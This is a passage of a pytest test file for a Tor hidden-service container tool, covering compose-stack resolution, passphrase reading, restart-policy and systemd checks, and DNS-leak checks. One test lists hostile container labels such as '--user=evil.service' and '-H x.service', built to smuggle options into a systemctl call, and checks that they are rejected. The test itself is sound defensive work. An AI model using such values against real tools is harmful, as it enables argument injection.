    assert check["ok"] is False and check["severity"] == "fail" and rc == hf.EXIT_FAIL
    check, _, _ = _apparmor_check(hf, monkeypatch, capsys, tmp_path, cli="docker",
                                  server="docker", podman_info="false",
                                  profile="docker-default")
    assert check["ok"] is True


def test_doctor_apparmor_podman_engine_without_podman_command_is_a_warning(
        hf, monkeypatch, capsys, tmp_path):
    """The engine is Podman (a remote socket) and its own report cannot be read:
    say so; do not fail a stack on Docker's wrong answer, and do not pass silently."""
    check, _rc, _ = _apparmor_check(hf, monkeypatch, capsys, tmp_path, cli="docker",
                                   server="podman", podman_info="false", profile="",
                                   podman_installed=False)
    assert check["ok"] is True and check["severity"] == "warn"
    assert "cannot tell" in check["detail"]


# ─────────────────────────────────────────────────────────────────────────────
# several compose stacks run a `tor` service: pick the current directory's
# ─────────────────────────────────────────────────────────────────────────────

def _fake_engine(hf, monkeypatch, stacks=None, engine="docker", podman=None, installed=None):
    """docker={project: workdir} (or `stacks`), podman={...}: each project runs a
    container <project>-tor-1 under that engine. A project listed under both is
    ONE container reached through two CLIs (Docker CLI on Podman's socket)."""
    held = {"docker": stacks or {}, "podman": podman or {}}
    if engine == "podman":
        held = {"docker": {}, "podman": stacks or {}}
    ids = {p: (p[0] * 64) for e in held.values() for p in e}
    present = installed if installed is not None else (
        ("docker", "podman") if podman is not None else (engine,))
    monkeypatch.setattr(hf.shutil, "which",
                        lambda n: f"/usr/bin/{n}" if n in present else None)
    monkeypatch.setitem(hf._run_state, "engine", None)
    monkeypatch.setitem(hf._run_state, "resolved", {})
    monkeypatch.delenv("HIDDENFORGE_ENGINE", raising=False)

    def run(cmd, **kw):
        mine = held[cmd[0]]
        if cmd[1] == "inspect" and "--format" not in cmd:
            return subprocess.CompletedProcess(cmd, 1, "", "Error: No such object")
        if cmd[1] == "ps":
            if "label=com.docker.compose.service=tor" not in cmd:
                return subprocess.CompletedProcess(cmd, 0, "", "")
            return subprocess.CompletedProcess(
                cmd, 0, "".join(ids[p][:12] + "\n" for p in mine), "")
        if cmd[1] == "inspect":
            out = ""
            for want in cmd[4:]:
                for proj, workdir in mine.items():
                    if ids[proj].startswith(want):
                        labels = {"com.docker.compose.service": "tor",
                                  "com.docker.compose.project": proj,
                                  "com.docker.compose.project.working_dir": workdir}
                        out += f"{ids[proj]}|/{proj}-tor-1|{json.dumps(labels)}\n"
            return subprocess.CompletedProcess(cmd, 0, out, "")
        return subprocess.CompletedProcess(cmd, 1, "", "")

    monkeypatch.setattr(hf, "_run", run)
    monkeypatch.setattr(hf, "_engine", lambda: hf._run_state["engine"] or engine)
    monkeypatch.delenv("COMPOSE_PROJECT_NAME", raising=False)
    return ids


def test_resolve_container_single_stack_is_used_from_anywhere(hf, monkeypatch, tmp_path):
    ids = _fake_engine(hf, monkeypatch, {"solo": "/srv/solo"})
    monkeypatch.chdir(tmp_path)
    assert hf._resolve_container("tor") == ids["solo"]


def test_resolve_container_prefers_the_current_directorys_stack(hf, monkeypatch, tmp_path):
    ids = _fake_engine(hf, monkeypatch, {"alpha": "/srv/a", "bravo": "/srv/b"})
    for name in ("alpha", "bravo"):
        d = tmp_path / name
        d.mkdir()
        monkeypatch.chdir(d)
        assert hf._resolve_container("tor") == ids[name]


def test_resolve_container_default_project_name_is_normalised_like_compose(
        hf, monkeypatch, tmp_path):
    ids = _fake_engine(hf, monkeypatch, {"myapp_2": "/x", "other": "/y"})
    d = tmp_path / "My App_2"
    d.mkdir()
    monkeypatch.chdir(d)
    assert hf._resolve_container("tor") == ids["myapp_2"]


def test_resolve_container_compose_project_name_overrides_the_directory(
        hf, monkeypatch, tmp_path):
    ids = _fake_engine(hf, monkeypatch, {"alpha": "/srv/a", "bravo": "/srv/b"})
    (tmp_path / "alpha").mkdir()
    monkeypatch.chdir(tmp_path / "alpha")
    monkeypatch.setenv("COMPOSE_PROJECT_NAME", "bravo")
    assert hf._resolve_container("tor") == ids["bravo"]


def test_resolve_container_working_dir_label_matches_a_renamed_project(
        hf, monkeypatch, tmp_path):
    """`docker compose -p name` gives a project that is not the directory's name."""
    ids = _fake_engine(hf, monkeypatch, {"ione": str(tmp_path / "one"),
                                         "two2": str(tmp_path / "two")})
    (tmp_path / "two").mkdir()
    monkeypatch.chdir(tmp_path / "two")
    assert hf._resolve_container("tor") == ids["two2"]


def test_a_subdirectory_of_a_stack_belongs_to_that_stack(hf, monkeypatch, tmp_path):
    """The working-dir label is the stack's folder; `cd deploy/scripts` inside it is
    still that stack, and used to be reported as ambiguous."""
    ids = _fake_engine(hf, monkeypatch, {"ione": str(tmp_path / "one"),
                                         "two2": str(tmp_path / "two")})
    (tmp_path / "two" / "sub" / "deeper").mkdir(parents=True)
    monkeypatch.chdir(tmp_path / "two" / "sub" / "deeper")
    assert hf._resolve_container("tor") == ids["two2"]


def test_a_folder_that_only_starts_with_the_stacks_name_is_not_inside_it(
        hf, monkeypatch, tmp_path):
    _fake_engine(hf, monkeypatch, {"ione": str(tmp_path / "one"),
                                   "two2": str(tmp_path / "two")})
    (tmp_path / "one-extra").mkdir()
    monkeypatch.chdir(tmp_path / "one-extra")
    with pytest.raises(hf.AmbiguousContainer):
        hf._resolve_container("tor")


def test_of_nested_stacks_the_deeper_folder_wins(hf, monkeypatch, tmp_path):
    ids = _fake_engine(hf, monkeypatch, {"outer": str(tmp_path / "srv"),
                                         "inner": str(tmp_path / "srv" / "inner")})
    (tmp_path / "srv" / "inner" / "x").mkdir(parents=True)
    monkeypatch.chdir(tmp_path / "srv" / "inner" / "x")
    assert hf._resolve_container("tor") == ids["inner"]
    monkeypatch.chdir(tmp_path / "srv")
    hf._run_state["resolved"] = {}
    assert hf._resolve_container("tor") == ids["outer"]


def test_the_name_key_of_the_compose_file_is_the_projects_name(hf, monkeypatch, tmp_path):
    """`name:` at the top of compose.yml beats the folder's name in Compose."""
    ids = _fake_engine(hf, monkeypatch, {"blue": "/srv/b", "green": "/srv/g"})
    (tmp_path / "deploy").mkdir()
    (tmp_path / "deploy" / "compose.yml").write_text(
        "# my stack\nname: \"green\"   # not the folder\nservices:\n  tor: {}\n")
    monkeypatch.chdir(tmp_path / "deploy")
    assert hf._resolve_container("tor") == ids["green"]


def test_compose_project_name_in_dot_env_is_the_projects_name(hf, monkeypatch, tmp_path):
    ids = _fake_engine(hf, monkeypatch, {"blue": "/srv/b", "green": "/srv/g"})
    (tmp_path / "deploy").mkdir()
    (tmp_path / "deploy" / "compose.yml").write_text("name: blue\nservices: {}\n")
    (tmp_path / "deploy" / ".env").write_text("A=1\nexport COMPOSE_PROJECT_NAME='green'\n")
    monkeypatch.chdir(tmp_path / "deploy")
    assert hf._resolve_container("tor") == ids["green"]


def test_the_project_directory_is_found_from_a_subfolder(hf, monkeypatch, tmp_path):
    ids = _fake_engine(hf, monkeypatch, {"blue": "/srv/b", "green": "/srv/g"})
    (tmp_path / "deploy" / "scripts").mkdir(parents=True)
    (tmp_path / "deploy" / "compose.yaml").write_text("name: green\nservices: {}\n")
    monkeypatch.chdir(tmp_path / "deploy" / "scripts")
    assert hf._resolve_container("tor") == ids["green"]


def test_an_interpolated_project_name_is_not_guessed(hf, monkeypatch, tmp_path):
    _fake_engine(hf, monkeypatch, {"blue": "/srv/b", "green": "/srv/g"})
    (tmp_path / "deploy").mkdir()
    (tmp_path / "deploy" / "compose.yml").write_text("name: ${STACK}\nservices: {}\n")
    monkeypatch.chdir(tmp_path / "deploy")
    with pytest.raises(hf.AmbiguousContainer):
        hf._resolve_container("tor")


def test_a_podman_stack_is_found_when_docker_holds_nothing(hf, monkeypatch, tmp_path, capsys):
    """Without DOCKER_HOST the CLI asked rootful Docker only. Podman is asked too."""
    ids = _fake_engine(hf, monkeypatch, {}, podman={"pod": "/srv/pod"})
    monkeypatch.chdir(tmp_path)
    assert hf._resolve_container("tor") == ids["pod"]
    assert hf._engine() == "podman"
    assert "runs under podman, not docker" in capsys.readouterr().err


def test_the_cwd_stack_wins_across_engines(hf, monkeypatch, tmp_path):
    """Docker runs somebody else's tor; the stack of this directory is in Podman."""
    ids = _fake_engine(hf, monkeypatch, {"other": "/srv/o"}, podman={"mine": "/srv/m"})
    (tmp_path / "mine").mkdir()
    monkeypatch.chdir(tmp_path / "mine")
    assert hf._resolve_container("tor") == ids["mine"]
    assert hf._engine() == "podman"


def test_one_container_seen_through_both_clis_counts_once(hf, monkeypatch, tmp_path, capsys):
    """Docker CLI on Podman's socket lists the same container Podman does."""
    ids = _fake_engine(hf, monkeypatch, {"pod": "/srv/pod"}, podman={"pod": "/srv/pod"})
    monkeypatch.chdir(tmp_path)
    assert hf._resolve_container("tor") == ids["pod"]
    assert hf._engine() == "docker"
    assert capsys.readouterr().err == ""


def test_ambiguity_across_engines_names_the_engines(hf, monkeypatch, tmp_path):
    _fake_engine(hf, monkeypatch, {"alpha": "/srv/a"}, podman={"bravo": "/srv/b"})
    monkeypatch.chdir(tmp_path)
    with pytest.raises(hf.AmbiguousContainer) as exc:
        hf._resolve_container("tor")
    assert "alpha-tor-1 (project alpha, folder /srv/a, docker)" in str(exc.value)
    assert "bravo-tor-1 (project bravo, folder /srv/b, podman)" in str(exc.value)


def test_a_pinned_engine_is_the_only_one_asked(hf, monkeypatch, tmp_path):
    _fake_engine(hf, monkeypatch, {}, podman={"pod": "/srv/pod"})
    monkeypatch.setenv("HIDDENFORGE_ENGINE", "docker")
    monkeypatch.setattr(hf, "_engine", lambda: "docker")
    monkeypatch.chdir(tmp_path)
    assert hf._resolve_container("tor") is None


def test_not_found_says_which_engines_were_asked(hf, monkeypatch, tmp_path):
    _fake_engine(hf, monkeypatch, {}, podman={})
    monkeypatch.chdir(tmp_path)
    info, err = hf._docker_inspect("tor")
    assert info is None and "asked docker, podman" in err


@pytest.mark.parametrize("command", ["status", "doctor", "show"])
def test_ambiguous_stacks_fail_and_list_the_candidates(hf, monkeypatch, tmp_path, capsys,
                                                       command):
    _fake_engine(hf, monkeypatch, {"alpha": "/srv/a", "bravo": "/srv/b"})
    (tmp_path / "elsewhere").mkdir()
    monkeypatch.chdir(tmp_path / "elsewhere")
    argv = [command, "--container", "tor", "--keys", str(tmp_path), "--json"]
    if command == "show":
        argv += ["--name", "myapp"]
    rc = hf.main(argv)
    doc = json.loads(capsys.readouterr().out)
    assert rc == hf.EXIT_USAGE and doc["ok"] is False
    err = doc["error"]
    assert "alpha-tor-1" in err and "bravo-tor-1" in err
    # exactly how to choose: a name to pass, or the folder to be in
    assert "--container alpha-tor-1" in err and "cd into the folder" in err
    assert "/srv/a" in err and "/srv/b" in err


def test_a_container_is_resolved_once_however_often_it_is_asked_for(
        hf, monkeypatch, tmp_path):
    """`status` resolved three times and `show` once per service, each time
    running a docker and a podman process to look again."""
    ids = _fake_engine(hf, monkeypatch, {"alpha": "/srv/a"}, podman={})
    probes = []
    run = hf._run
    monkeypatch.setattr(hf, "_run", lambda cmd, **kw: (probes.append(cmd), run(cmd, **kw))[1])
    monkeypatch.chdir(tmp_path)
    assert [hf._resolve_container("tor") for _ in range(3)] == [ids["alpha"]] * 3
    once = len(probes)
    assert once > 0
    hf._run_state.update(resolved={}, engine=None)
    probes.clear()
    hf._resolve_container("tor")
    assert len(probes) == once


def test_show_asks_the_engines_once_for_all_its_services(hf, monkeypatch, tmp_path):
    keys = tmp_path / "keys"
    for n in ("one", "two", "three"):
        (keys / n).mkdir(parents=True)
        os.chmod(keys / n, 0)
    _fake_engine(hf, monkeypatch, {"alpha": "/srv/a"}, podman={})
    probes = []
    run = hf._run
    monkeypatch.setattr(hf, "_run", lambda cmd, **kw: (probes.append(cmd), run(cmd, **kw))[1])
    monkeypatch.chdir(tmp_path)
    try:
        hf.main(["show", "--container", "tor", "--keys", str(keys)])
    finally:
        for n in ("one", "two", "three"):
            os.chmod(keys / n, 0o700)
    assert sum(c[:3] == ["docker", "inspect", "tor"] for c in probes) == 1
    assert sum(c[:3] == ["podman", "inspect", "tor"] for c in probes) == 1
    assert sum(c[:2] == ["docker", "ps"] for c in probes) == 2   # the two compose labels


def test_an_ambiguous_answer_is_remembered_too(hf, monkeypatch, tmp_path):
    _fake_engine(hf, monkeypatch, {"alpha": "/srv/a", "bravo": "/srv/b"})
    monkeypatch.chdir(tmp_path)
    for _ in range(2):
        with pytest.raises(hf.AmbiguousContainer):
            hf._resolve_container("tor")


def test_exact_container_name_is_never_ambiguous(hf, monkeypatch, tmp_path):
    _fake_engine(hf, monkeypatch, {"alpha": "/srv/a", "bravo": "/srv/b"})
    run = hf._run
    monkeypatch.setattr(hf, "_run", lambda cmd, **kw: (
        subprocess.CompletedProcess(cmd, 0, "[{}]", "") if cmd[:3] == ["docker", "inspect",
                                                                       "bravo-tor-1"]
        else run(cmd, **kw)))
    assert hf._resolve_container("bravo-tor-1") == "bravo-tor-1"


# ─────────────────────────────────────────────────────────────────────────────
# a passphrase file handed to the container's tor user (rootless Podman, --no-root)
# ─────────────────────────────────────────────────────────────────────────────

def _unreadable_passphrase(hf, monkeypatch, tmp_path, *, owner_is_other=True,
                           podman=True, unshare_rc=0, unshare_out="s3cret\n"):
    f = tmp_path / "key-passphrase.txt"
    f.write_text("hidden\n")
    real = Path.read_bytes

    def read_bytes(self):
        if self == f:
            raise PermissionError(13, "Permission denied", str(f))
        return real(self)

    monkeypatch.setattr(Path, "read_bytes", read_bytes)
    if owner_is_other:
        monkeypatch.setattr(hf.os, "getuid", lambda: os.stat(f).st_uid + 1)
    monkeypatch.setattr(hf.shutil, "which", lambda n: "/usr/bin/podman" if podman else None)
    calls = []

    def run(cmd, **kw):
        calls.append(cmd)
        return subprocess.CompletedProcess(cmd, unshare_rc, unshare_out, "")

    monkeypatch.setattr(hf, "_run", run)
    return f, calls


def test_passphrase_owned_by_the_tor_subuid_is_read_through_podman_unshare(
        hf, monkeypatch, tmp_path):
    f, calls = _unreadable_passphrase(hf, monkeypatch, tmp_path)
    args = type("A", (), {"passphrase_file": str(f)})()
    assert hf._passphrase(args) == "s3cret"
    assert ["podman", "unshare", "cat", "--", str(f)] in calls


@pytest.mark.parametrize("kw", [
    dict(owner_is_other=False),     # the operator's own file: a chmod problem
    dict(podman=False),             # no user namespace to read it through
    dict(unshare_rc=1, unshare_out=""),
])
def test_passphrase_permission_error_stays_an_error_when_unshare_cannot_help(
        hf, monkeypatch, tmp_path, kw):
    f, _ = _unreadable_passphrase(hf, monkeypatch, tmp_path, **kw)
    args = type("A", (), {"passphrase_file": str(f)})()
    with pytest.raises(PermissionError):
        hf._passphrase(args)


def test_unseal_keys_reads_the_readme_passphrase_file_form(hf, monkeypatch, tmp_path, capsys):
    f, calls = _unreadable_passphrase(hf, monkeypatch, tmp_path)
    keys = tmp_path / "keys"
    keys.mkdir()
    seen = {}

    def fake_run(cmd, **kw):
        seen["cmd"], seen["input"] = cmd, kw.get("input")
        return subprocess.CompletedProcess(cmd, 0, json.dumps(
            {"ok": True, "exit_code": 0, "unsealed": True}) + "\n", "")

    monkeypatch.setattr(hf, "_engine", lambda: "podman")
    monkeypatch.setattr(hf.subprocess, "run", fake_run)
    rc = hf.main(["unseal-keys", "--keys", str(keys), "--name", "myapp",
                  "--passphrase-file", str(f), "--json"])
    assert rc == 0 and seen["input"] == "s3cret\n"
    assert ["podman", "unshare", "cat", "--", str(f)] in calls


def _restart_checks(hf, monkeypatch, capsys, tmp_path, policy, engine,
                    linger="Linger=yes", unit="enabled"):
    os.chmod(tmp_path, 0o700)
    info = _fake_inspect()
    info["HostConfig"]["RestartPolicy"] = {"Name": policy} if policy is not None else None
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (info, None))
    monkeypatch.setattr(hf, "_resolve_container", lambda c: "cid")
    monkeypatch.setattr(hf, "_inspect", lambda c: {})
    monkeypatch.setattr(hf, "_engine", lambda: engine)
    monkeypatch.setattr(hf, "_is_rootless", lambda: engine == "podman")
    monkeypatch.setenv("USER", "someone")

    def run(cmd, **kw):
        if cmd[0] == "loginctl":
            return subprocess.CompletedProcess(cmd, 0, linger + "\n", "")
        if cmd[:2] == ["systemctl", "--user"]:
            return subprocess.CompletedProcess(cmd, 0, unit + "\n", "")
        return subprocess.CompletedProcess(cmd, 1, "", "")

    monkeypatch.setattr(hf, "_run", run)
    hf.main(["doctor", "--container", "tor", "--keys", str(tmp_path), "--json"])
    doc = json.loads(capsys.readouterr().out)
    return {c["check"]: c for c in doc["checks"]}, doc


@pytest.mark.parametrize("engine", ["docker", "podman"])
@pytest.mark.parametrize("policy", ["no", "", None])
def test_no_restart_policy_is_a_failure(hf, monkeypatch, capsys, tmp_path, engine, policy):
    """The container heals by exiting and being restarted. Without a policy every
    one of those exits is an outage until someone notices."""
    checks, doc = _restart_checks(hf, monkeypatch, capsys, tmp_path, policy, engine)
    c = checks["the container is restarted when it exits (restart policy)"]
    assert c["ok"] is False and c["severity"] == "fail"
    assert doc["ok"] is False


@pytest.mark.parametrize("policy", ["unless-stopped", "always"])
def test_docker_accepts_both_restarting_policies(hf, monkeypatch, capsys, tmp_path, policy):
    checks, _doc = _restart_checks(hf, monkeypatch, capsys, tmp_path, policy, "docker")
    assert checks["the container is restarted when it exits (restart policy)"]["ok"] is True


@pytest.mark.parametrize("policy, ok", [("always", True), ("unless-stopped", False),
                                        ("on-failure", False)])
def test_podman_needs_always_to_survive_a_reboot(hf, monkeypatch, capsys, tmp_path,
                                                 policy, ok):
    """podman-restart.service starts only restart-policy=always containers.
    Measured with real reboots: unless-stopped stayed Exited."""
    checks, _doc = _restart_checks(hf, monkeypatch, capsys, tmp_path, policy, "podman")
    c = checks["the container comes back after a reboot (Podman restarts only `always`)"]
    assert c["ok"] is ok and c["severity"] == "warn"


@pytest.mark.parametrize("linger, unit, ok_linger, ok_unit", [
    ("Linger=yes", "enabled", True, True),
    ("Linger=no", "disabled", False, False),
])
def test_podman_boot_prerequisites_are_checked(hf, monkeypatch, capsys, tmp_path,
                                               linger, unit, ok_linger, ok_unit):
    checks, _doc = _restart_checks(hf, monkeypatch, capsys, tmp_path, "always", "podman",
                                   linger=linger, unit=unit)
    assert checks["user services run without a login session (linger)"]["ok"] is ok_linger
    unit_check = checks["podman-restart.service is enabled (starts containers at boot)"]
    assert unit_check["ok"] is ok_unit
    if not ok_unit:
        assert "systemctl --user enable podman-restart.service" in unit_check["detail"]


CONMON = 4242


def _systemd_doctor(hf, monkeypatch, capsys, tmp_path, label, show_out, engine="podman",
                    conmon_pid=CONMON, user_show=None):
    """doctor against a container with no engine restart policy, run by a unit.

    `show_out` answers `systemctl show` (both scopes unless `user_show` gives the
    --user answer separately); `conmon_pid` is the container's conmon process.
    """
    os.chmod(tmp_path, 0o700)
    info = _fake_inspect()
    info["HostConfig"]["RestartPolicy"] = {"Name": "no"}
    info["Config"] = {"Labels": {"PODMAN_SYSTEMD_UNIT": label}}
    if conmon_pid is not None:
        info["State"]["ConmonPid"] = conmon_pid
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (info, None))
    monkeypatch.setattr(hf, "_resolve_container", lambda c: "cid")
    monkeypatch.setattr(hf, "_inspect", lambda c: {})
    monkeypatch.setattr(hf, "_engine", lambda: engine)
    monkeypatch.setattr(hf, "_is_rootless", lambda: engine == "podman")
    monkeypatch.setenv("USER", "someone")
    calls = []

    def run(cmd, **kw):
        calls.append(cmd)
        if cmd[0] == "loginctl":
            return subprocess.CompletedProcess(cmd, 0, "Linger=yes\n", "")
        if cmd[0] == "systemctl" and "show" in cmd:
            out = user_show if ("--user" in cmd and user_show is not None) else show_out
            if out is None:
                return subprocess.CompletedProcess(cmd, 1, "", "not found")
            return subprocess.CompletedProcess(cmd, 0, out, "")
        return subprocess.CompletedProcess(cmd, 1, "", "")

    monkeypatch.setattr(hf, "_run", run)
    hf.main(["doctor", "--container", "tor", "--keys", str(tmp_path), "--json"])
    doc = json.loads(capsys.readouterr().out)
    return {c["check"]: c for c in doc["checks"]}, calls


RESTART = "the container is restarted when it exits (restart policy)"
UNIT_BOOT = "the container comes back after a reboot (its systemd unit is enabled)"


def test_a_systemd_unit_with_restart_always_is_a_restart_policy(hf, monkeypatch,
                                                                capsys, tmp_path):
    """A container run by a systemd unit (the forge deployment) has no engine
    policy; the unit restarts it. doctor used to FAIL that working setup."""
    checks, _ = _systemd_doctor(
        hf, monkeypatch, capsys, tmp_path, "hiddenforge.service",
        f"LoadState=loaded\nRestart=always\nUnitFileState=enabled\nMainPID={CONMON}\n")
    # A unit in the right shape is a WARNING, not a pass: doctor cannot prove
    # the unit recreates the container (see _append_systemd_restart_checks).
    assert checks[RESTART]["ok"] is False and checks[RESTART]["severity"] == "warn"
    assert "hiddenforge.service" in checks[RESTART]["detail"]
    assert "podman kill" in checks[RESTART]["detail"]
    assert checks[UNIT_BOOT]["ok"] is True


@pytest.mark.parametrize("restart", ["no", "on-failure", "on-success", ""])
def test_a_systemd_unit_that_does_not_always_restart_fails(hf, monkeypatch, capsys,
                                                          tmp_path, restart):
    checks, _ = _systemd_doctor(
        hf, monkeypatch, capsys, tmp_path, "hiddenforge.service",
        f"LoadState=loaded\nRestart={restart}\nUnitFileState=enabled\nMainPID={CONMON}\n")
    assert checks[RESTART]["ok"] is False and checks[RESTART]["severity"] == "fail"
    assert "Restart=always" in checks[RESTART]["detail"]


def test_a_disabled_systemd_unit_warns_about_reboots(hf, monkeypatch, capsys, tmp_path):
    checks, _ = _systemd_doctor(
        hf, monkeypatch, capsys, tmp_path, "hiddenforge.service",
        f"LoadState=loaded\nRestart=always\nUnitFileState=disabled\nMainPID={CONMON}\n")
    assert checks[UNIT_BOOT]["ok"] is False and checks[UNIT_BOOT]["severity"] == "warn"


def test_an_unreadable_systemd_unit_is_not_trusted(hf, monkeypatch, capsys, tmp_path):
    checks, _ = _systemd_doctor(hf, monkeypatch, capsys, tmp_path,
                                "gone.service", None)
    assert checks[RESTART]["ok"] is False and checks[RESTART]["severity"] == "fail"


def test_a_label_naming_an_unrelated_unit_does_not_pass(hf, monkeypatch, capsys, tmp_path):
    """The reviewer's attack: label the container with a system unit that has
    Restart=always but does not run it. The conmon process is not in that unit's
    cgroup, so the label proves nothing."""
    checks, _ = _systemd_doctor(
        hf, monkeypatch, capsys, tmp_path, "systemd-journald.service",
        "LoadState=loaded\nRestart=always\nUnitFileState=static\nMainPID=611\n")
    assert checks[RESTART]["ok"] is False and checks[RESTART]["severity"] == "fail"
    assert "main process" in checks[RESTART]["detail"]


def test_the_system_scope_counts_only_when_it_runs_the_container(hf, monkeypatch,
                                                                capsys, tmp_path):
    """User bus unreachable, system scope answers for a same-named unit whose main
    process is something else: not trusted. One whose main process is conmon: trusted."""
    elsewhere = "LoadState=loaded\nRestart=always\nUnitFileState=enabled\nMainPID=777\n"
    checks, _ = _systemd_doctor(hf, monkeypatch, capsys, tmp_path, "hiddenforge.service",
                                elsewhere, user_show=None)
    assert checks[RESTART]["severity"] == "fail"
    checks, _ = _systemd_doctor(hf, monkeypatch, capsys, tmp_path, "hiddenforge.service",
                                elsewhere, conmon_pid=777)
    assert checks[RESTART]["severity"] == "warn"


def test_a_wrapper_unit_that_outlives_the_container_does_not_pass(hf, monkeypatch,
                                                                 capsys, tmp_path):
    """Review reproduced it on real podman: a unit that runs `podman run -d` and
    then idles has conmon in its cgroup but stays active when the container dies,
    so its Restart= never fires. Its main process is the idler, not conmon."""
    checks, _ = _systemd_doctor(
        hf, monkeypatch, capsys, tmp_path, "hiddenforge.service",
        "LoadState=loaded\nRestart=always\nUnitFileState=enabled\nMainPID=31337\n")
    assert checks[RESTART]["ok"] is False


@pytest.mark.parametrize("extra, ok", [
    ("", True),
    ("RemainAfterExit=no\nExitType=main\n", True),
    ("RemainAfterExit=yes\n", False),
    ("ExitType=cgroup\n", False),
])
def test_the_unit_must_end_when_the_container_ends(hf, monkeypatch, capsys, tmp_path,
                                                   extra, ok):
    """Measured by review on real podman: RemainAfterExit=yes keeps the unit
    "active (exited)" after the container dies, so Restart= never fires."""
    checks, _ = _systemd_doctor(
        hf, monkeypatch, capsys, tmp_path, "hiddenforge.service",
        f"LoadState=loaded\nRestart=always\nUnitFileState=enabled\nMainPID={CONMON}\n" + extra)
    # recognised shape -> warning; anything else -> failure
    assert checks[RESTART]["ok"] is False
    assert (checks[RESTART]["severity"] == "warn") is ok


def test_a_unit_without_a_main_process_is_not_trusted(hf, monkeypatch, capsys, tmp_path):
    """MainPID=0 (a forking `podman run -d` beside a network helper) leaves systemd
    with nothing to watch; judging the other processes by name was spoofable."""
    checks, _ = _systemd_doctor(
        hf, monkeypatch, capsys, tmp_path, "hiddenforge.service",
        "LoadState=loaded\nRestart=always\nUnitFileState=enabled\nMainPID=0\n")
    assert checks[RESTART]["ok"] is False
    assert "conmon-pidfile" in checks[RESTART]["detail"]


def test_a_container_whose_conmon_cannot_be_located_is_not_trusted(hf, monkeypatch,
                                                                   capsys, tmp_path):
    checks, _ = _systemd_doctor(
        hf, monkeypatch, capsys, tmp_path, "hiddenforge.service",
        f"LoadState=loaded\nRestart=always\nUnitFileState=enabled\nMainPID={CONMON}\n",
        conmon_pid=None)
    assert checks[RESTART]["ok"] is False


def test_a_quadlet_unit_is_described_not_told_to_enable(hf, monkeypatch, capsys, tmp_path):
    """Generated units cannot be `systemctl enable`d; the advice must not say to."""
    checks, _ = _systemd_doctor(
        hf, monkeypatch, capsys, tmp_path, "hiddenforge.service",
        f"LoadState=loaded\nRestart=always\nUnitFileState=generated\nMainPID={CONMON}\n")
    assert checks[UNIT_BOOT]["ok"] is False and checks[UNIT_BOOT]["severity"] == "warn"
    assert "enable" not in checks[UNIT_BOOT]["detail"].split(";", 1)[1].replace("[Install]", "")
    assert "[Install]" in checks[UNIT_BOOT]["detail"]


def test_run_reports_a_missing_program_instead_of_raising(hf):
    """systemctl is absent on hosts without systemd; doctor must report, not crash."""
    r = hf._run(["hiddenforge-no-such-program-xyz", "--version"])
    assert r.returncode == 127
    assert "hiddenforge-no-such-program-xyz" in r.stderr


@pytest.mark.parametrize("label", ["--user=evil.service", "-H x.service", "a b.service",
                                   "noservice", "x.service\n"])
def test_a_hostile_unit_label_never_reaches_systemctl(hf, monkeypatch, capsys,
                                                      tmp_path, label):
    """The label is set by whoever created the container. A value starting with
    '-' would be parsed by systemctl as an option."""
    checks, calls = _systemd_doctor(
        hf, monkeypatch, capsys, tmp_path, label,
        f"LoadState=loaded\nRestart=always\nUnitFileState=enabled\nMainPID={CONMON}\n")
    assert not any(c[0] == "systemctl" and "show" in c for c in calls)
    assert checks[RESTART]["ok"] is False


@pytest.mark.parametrize("env, ok, named", [
    (["FORGEJO_TOR_SERVICE_HOSTS=80:localhost:3000"], True, []),
    (["A_TOR_SERVICE_HOSTS=80:127.0.0.1:8080,443:[::1]:443"], True, []),
    (["A_TOR_SERVICE_HOSTS=80:8080"], True, []),
    (["A_TOR_SERVICE_HOSTS=80:web:80", "B_TOR_SERVICE_HOSTS=80:LOCALHOST:81"], False, ["web"]),
    (["PATH=/usr/bin", "A_TOR_SERVICE_HOSTS=80:db.internal:5432,81:10.0.0.2:81"],
     False, ["db.internal"]),
    (["A_TOR_SERVICE_HOSTS=80:999.1.1.1:80,81:010.0.0.1:81, 82: web :82"], False, ["web"]),
])
def test_host_network_dns_check_looks_at_backend_names(hf, tmp_path, capsys, monkeypatch,
                                                       env, ok, named):
    """`dns:` cannot be set on a host-network container, so telling the operator
    to set it was advice they could not follow. What decides whether a query
    leaves is whether any backend is a name."""
    os.chmod(tmp_path, 0o700)
    info = _fake_inspect()
    info["HostConfig"]["NetworkMode"] = "host"
    info["HostConfig"]["Dns"] = []
    info["Config"] = {"Env": env}
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (info, None))
    monkeypatch.setattr(hf, "_resolve_container", lambda c: "cid")
    monkeypatch.setattr(hf, "_inspect", lambda c: {})
    hf.main(["doctor", "--container", "tor", "--keys", str(tmp_path), "--json"])
    doc = json.loads(capsys.readouterr().out)
    check = next(c for c in doc["checks"] if c["check"] == "no DNS query leaves the container")
    assert check["ok"] is ok and check["severity"] == "warn"
    assert "dns: 127.0.0.1" not in check["detail"]
    for n in named:
        assert n in check["detail"]


def test_doctor_flags_missing_torrc_directive(hf, tmp_path, capsys, monkeypatch):
    os.chmod(tmp_path, 0o700)
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (_fake_inspect(), None))
    monkeypatch.setattr(hf, "_resolve_container", lambda c: "cid")
    monkeypatch.setattr(hf, "_inspect", lambda c: {"torrc": "ClientOnly 1\n"})
    rc = hf.main(["doctor", "--container", "tor", "--keys", str(tmp_path), "--json"])
    assert rc == hf.EXIT_FAIL
    doc = json.loads(capsys.readouterr().out)
    assert any("hardening directive" in f for f in doc["failures"])


def test_doctor_passes_when_torrc_is_complete(hf, tmp_path, capsys, monkeypatch):
    os.chmod(tmp_path, 0o751)  # noqa: S103 - what the container sets; 0700 would fail
    torrc = "\n".join(hf.HARDENING_DIRECTIVES)
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (_fake_inspect(), None))
    monkeypatch.setattr(hf, "_resolve_container", lambda c: "cid")
    monkeypatch.setattr(hf, "_inspect", lambda c: {"torrc": torrc})
    rc = hf.main(["doctor", "--container", "tor", "--keys", str(tmp_path), "--json"])
    assert rc == 0
    doc = json.loads(capsys.readouterr().out)
    assert doc["ok"] is True


def _vanity_run(hf, monkeypatch, keys, out, err=""):
    monkeypatch.setattr(hf, "_engine", lambda: "docker")
    monkeypatch.setattr(hf.subprocess, "run", lambda cmd, **kw: subprocess.CompletedProcess(
        cmd, 0, out, err))
    return hf.main(["vanity", "--prefix", "hf", "--name", "vt", "--keys", str(keys)])


def test_vanity_without_json_reports_host_paths(hf, monkeypatch, tmp_path, capsys):
    """The generator names its files as the container sees them (/keys/...), and a
